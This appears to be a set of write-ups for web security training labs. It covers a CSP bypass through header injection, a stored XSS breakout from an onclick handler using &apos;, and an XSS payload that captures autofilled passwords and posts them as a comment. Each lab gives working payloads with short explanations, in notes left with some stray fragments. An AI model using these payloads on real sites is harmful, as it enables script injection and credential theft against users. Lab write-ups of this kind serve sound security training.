Concept: The application reflects user input into the token parameter, which is injected into the Content-Security-Policy response header. By injecting a new CSP directive (;script-src-elem 'unsafe-inline'), we override the existing script-src 'self' policy and enable inline script execution.

Payload (URL-encoded):
```text
/?search=%3Cscript%3Ealert%281%29%3C%2Fscript%3E&token=;script-src-elem%20%27unsafe-inline%27
Explanation:

· token=;script-src-elem 'unsafe-inline' injects a new directive into the CSP header.
· script-src-elem targets <script> elements and 'unsafe-inline' permits inline script execution.
· The search parameter contains <script>alert(1)</script>, which now executes because the CSP is bypassed.
You sent


## 🧪 Lab 28: Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped (Practitioner Level)

Concept: 
The comment's "Website" field is reflected inside an onclick event handler (tracker.track('...')). Angle brackets (<, >) and double quotes (") are HTML-encoded, while single quotes (') and backslashes (\) are escaped. However, the HTML entity &apos; (single quote) is not escaped, allowing us to break out of the JavaScript string inside the onclick handler.

Payload (in Website field via Burp Repeater):
```text
http://foo?&apos;);alert(document.domain);//
You sent
Explanation:

· http://foo? passes client-side URL validation.
· &apos; is decoded by the browser to ', closing the string inside tracker.track('...').
· ); closes the function call.
· alert(document.domain); executes the payload.
· // comments out the remaining code to prevent syntax errors.

Real-World Impact:

· Demonstrates that HTML entity encoding (&apos;) can bypass server-side escaping of single quotes, leading to stored XSS in event handlers.


## 🧪 Lab 28: Exploiting cross-site scripting to capture passwords (Practitioner Level)

Concept: Stored XSS in blog comments. The victim's browser password manager auto-fills fake username/password inputs injected via XSS. Using the onchange event, the credentials are exfiltrated. Since Burp Collaborator is unavailable in Community Edition, we used the CSRF approach to post the credentials as a new comment on the site itself.

Payload Used (Alternative Solution - without Collaborator):
```html
<input name=username id=username><input type=password name=password onchange="if(this.value){var d=new FormData();d.append('csrf',document.getElementsByName('csrf')[0].value);d.append('postId',5);d.append('comment',username.value+':'+this.value);d.append('name','leak');d.append('email','a@a.com');d.append('website','http://a');fetch('/post/comment',{method:'POST',mode:'no-cors',body:d})}">
You sent
Explanation:

· Fake username and password inputs trigger browser auto-fill.
· onchange fires when auto-fill completes.
· FormData captures the page's CSRF token and the victim's credentials.
· fetch('/post/comment') posts the credentials as a new comment from the victim's browser.

Real-World Impact:

· Password managers can be abused via XSS to steal credentials even with HttpOnly cookies.
· Account Takeover (ATO) is possible by logging in with the captured password.
· Mitigation: Strict CSP, output encoding, and re-authentication for sensitive actions.
